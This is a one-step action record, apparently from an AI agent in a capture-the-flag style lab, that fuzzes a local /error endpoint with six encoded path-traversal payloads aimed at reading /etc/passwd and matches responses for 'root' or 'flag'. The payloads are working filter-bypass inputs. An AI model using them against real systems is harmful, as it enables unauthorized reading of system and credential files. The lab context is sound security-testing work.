# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/"},"keyword":"root|flag|Trying to load|Internal Server","max-requests":6,"query":{"error_message":"test","error_type":"{{params(t)}}"},"url":"http://127.0.0.1:32820/error","variables":{"t":["%2e%2e%2fetc%2fpasswd","..%252fetc%2fpasswd","....//....//....//etc/passwd","..%c0%afetc%2fpasswd","js%2f..%2f..%2fetc%2fpasswd","css%2f..%2f..%2fetc%2fpasswd"]}},"identifier":"traversal_bypass"}
```

